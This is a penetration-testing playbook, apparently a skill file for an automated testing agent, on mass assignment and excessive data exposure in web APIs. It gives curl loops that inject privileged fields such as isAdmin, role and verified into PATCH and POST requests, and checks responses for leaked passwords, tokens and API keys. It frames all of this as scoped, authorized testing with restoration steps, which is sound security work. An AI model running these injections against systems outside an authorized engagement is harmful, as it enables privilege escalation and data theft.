---
name: vuln-mass-assignment
description: "Test object property-level authorization: inject privileged fields into create and update operations, check whether the server binds them, and look for excessive data exposure in responses. Implementation-focused companion to the spec inventory. Triggers: 'mass assignment', 'autobinding', 'parameter binding', 'privilege field injection', 'excessive data exposure', 'object property level authorization', 'api3', 'isadmin', 'role injection', 'vuln-mass-assignment'."
attack: [T1190]
cwe: [CWE-915]
wstg: [WSTG-ATHZ-02]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# Mass Assignment and Property-Level Authorization

The server trusts more of the request body than it should. This playbook proves which fields bind,
whether a privileged value survives a read-back, and whether responses leak more than the client
displayed.

This is OWASP API3. The related object-level check (whose object you may read) is `vuln-idor`; the
function-level check (which operation you may call) is `vuln-bfla`.

## Preconditions

- Engagement initialized via `engagement-start`; API host in `scope.txt`
- Operation inventory from `vuln-api-spec` — or, absent a spec, the create/update operations you
  established by hand
- Two accounts of different privilege where the engagement provides them; always at least one
  disposable object you own
- Session variables: create `/workspace/.secrets.env` once. Every command below sources it, so
  tokens stay out of the command lines and out of the evidence.
- `engagement-conventions` read — marker is `pwned-<engagement_id>`

```bash
docker exec kratos-tools bash -lc 'umask 077; printf "TOKEN=%s\nLOW_TOKEN=%s\n" "PASTE_USER_TOKEN" "PASTE_LOW_PRIV_TOKEN" > /workspace/.secrets.env'
```

## Phases

### Phase 1 — Learn the object shape from responses

Read before writing. A response shows the field names the server itself uses, including the ones the
UI never displays.

```bash
docker exec kratos-tools bash -lc '. /workspace/.secrets.env || exit 1; curl -s -H "Authorization: Bearer $TOKEN" "https://TARGET/api/v1/users/me" | jq -S . | tee /workspace/logs/vuln-mass-assignment/me.json'
```

```bash
# field inventory across two roles: differences are the interesting part
docker exec kratos-tools bash -lc '. /workspace/.secrets.env || exit 1; curl -s -H "Authorization: Bearer $TOKEN" "https://TARGET/api/v1/users/me" | jq -r "keys[]" | sort | tee /workspace/logs/vuln-mass-assignment/fields-self.txt'
```

Note every field that looks server-assigned: `id`, `role`, `isAdmin`, `is_staff`, `permissions`,
`tenantId`, `orgId`, `ownerId`, `verified`, `email_verified`, `status`, `balance`, `credits`,
`createdAt`, `plan`.

### Phase 2 — Establish the write baseline

One legitimate update, exactly as the client sends it, so any later change is attributable to your
injected field and not to the request shape.

```bash
docker exec kratos-tools bash -lc '. /workspace/.secrets.env || exit 1; curl -s -X PATCH -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" -d "{\"displayName\":\"pwned-ENGID\"}" "https://TARGET/api/v1/users/me" | jq -S . | tee /workspace/logs/vuln-mass-assignment/baseline.json'
```

Confirm the marker appears on read-back. If the baseline does not persist, stop — the endpoint is
not the surface you think it is.

### Phase 3 — Inject one privileged field at a time

Single field per request. Bundling them makes the result unreadable and, if something binds, you
cannot say which field did it.

```bash
docker exec kratos-tools bash -lc '. /workspace/.secrets.env || exit 1; for f in role isAdmin is_staff verified email_verified status plan credits; do code=$(curl -s -o /dev/null -w "%{http_code}" -X PATCH -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" -d "{\"$f\":\"pwned-ENGID\"}" "https://TARGET/api/v1/users/me"); echo "$f $code"; done | tee /workspace/logs/vuln-mass-assignment/inject.txt'
```

A `200` means the field was accepted syntactically — not that it bound. Always read back.

```bash
docker exec kratos-tools bash -lc '. /workspace/.secrets.env || exit 1; curl -s -H "Authorization: Bearer $TOKEN" "https://TARGET/api/v1/users/me" | jq -S . | tee /workspace/logs/vuln-mass-assignment/readback.json'
```

Compare `readback.json` against `baseline.json`. A field that now carries `pwned-ENGID`, or a boolean
that flipped, is a binding defect.

### Phase 4 — Boolean and enum fields

`pwned-ENGID` in an `isAdmin` field is usually rejected by type coercion and proves little. Send the
correct type, and use a value that is observable without granting you anything real.

```bash
docker exec kratos-tools bash -lc '. /workspace/.secrets.env || exit 1; for body in "{\"isAdmin\":true}" "{\"verified\":true}" "{\"role\":\"user\"}" "{\"plan\":\"free\"}"; do code=$(curl -s -o /dev/null -w "%{http_code}" -X PATCH -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" -d "$body" "https://TARGET/api/v1/users/me"); echo "$code $body"; done | tee /workspace/logs/vuln-mass-assignment/enums.txt'
```

Set a value you already legitimately hold wherever possible. If you must try a higher privilege
value, record the original state first and restore it in the same session — a privilege you gained by
accident is a privilege you now own.

### Phase 5 — Creation endpoints

`POST` create accepts a wider field set than `PATCH` in most implementations. Repeat Phases 3–4
against the create operation, then delete the object and record the deletion.

```bash
docker exec kratos-tools bash -lc '. /workspace/.secrets.env || exit 1; curl -s -X POST -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" -d "{\"name\":\"pwned-ENGID\",\"role\":\"pwned-ENGID\"}" "https://TARGET/api/v1/projects" | jq -S . | tee /workspace/logs/vuln-mass-assignment/create.json'
```

### Phase 6 — Excessive data exposure

A binding defect is about what the server accepts. This is about what it returns.

```bash
docker exec kratos-tools bash -lc '. /workspace/.secrets.env || exit 1; curl -s -H "Authorization: Bearer $TOKEN" "https://TARGET/api/v1/users?limit=5" | jq -S ".[0] // ." | tee /workspace/logs/vuln-mass-assignment/list-sample.json'
```

Report when a response carries `password`, `passwordHash`, `token`, `apiKey`, `secret`,
`internalNotes`, `ssn`, or another user's email — data the UI never shows the caller. Validate with
the lowest-privilege credential: exposure that only appears for an admin is a design choice, not a
finding.

### Phase 7 — Confirm and restore

- Re-send the single request that bound a field, and capture both directions
- Restore any mutated value you legitimately can (`role`, `plan`, `verified`)
- Delete objects created for the test
- Record every value you changed in the evidence package, even when you restored it

## Expected output

- The exact field name, endpoint, and request body that bound
- Whether the effect is persistent (read-back) or response-only
- Whether a response leaked fields the caller should not see, with the field list
- Every mutation made, with its restoration status

## Evidence

Save under `.pentest/engagement/<target>/evidence/vuln-mass-assignment-<object>-<field>/`:

- `request.txt` / `response.txt` — the binding request and the read-back that proves it
- `baseline.json`, `readback.json`, `inject.txt`, `enums.txt`, `create.json`, `list-sample.json`
- `README.md` — the field, the value, the original value, and whether it was restored

Append findings with class `vuln-mass-assignment`. Include the exact JSON key in the finding title;
`isAdmin` binding and `nickname` binding are not the same severity.

## PoC

**Persistence is the proof.**

- Send one field with a marker or a correct-typed value
- Read the object back and quote the persisted value
- State the original value and that you restored it

A `200` without a read-back is not evidence. Do not escalate a bound field into a real privilege
change unless the engagement explicitly covers it; the binding itself is the finding.

## Continuation

| Capability reached | Route | Condition |
|---|---|---|
| Bound field grants a real privilege change | `vuln-bfla` / `post-exploit` | in scope; blast radius and rollback recorded; restore afterwards |
| Tenant or owner field bindable | `vuln-idor` | in scope; two controlled tenants |
| State-changing business flow reachable | `vuln-business-logic` | in scope |
| Leaked fields include credentials or tokens | `report-generation` as critical | in scope; do not use the leaked secret |

## Next phase

- → `vuln-bfla` when the bound field maps to a function-level capability
- → `vuln-idor` when the bindable field is an object reference
- → `report-generation` when the field set is mapped

## Definition of done

- [ ] Property-level injection on create/update with own disposable objects; privileged field binding and response diff evidenced.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- Writes need own objects/blast radius; servers may silently ignore/normalize fields; role/tenant injection needs approval; schema confidence applies.

## References

- OWASP API Security Top 10 — API3: https://owasp.org/API-Security/editions/2023/en/0x11-t10/
- OWASP WSTG — Business logic testing: https://owasp.org/www-project-web-security-testing-guide/
- PortSwigger — Mass assignment: https://portswigger.net/web-security
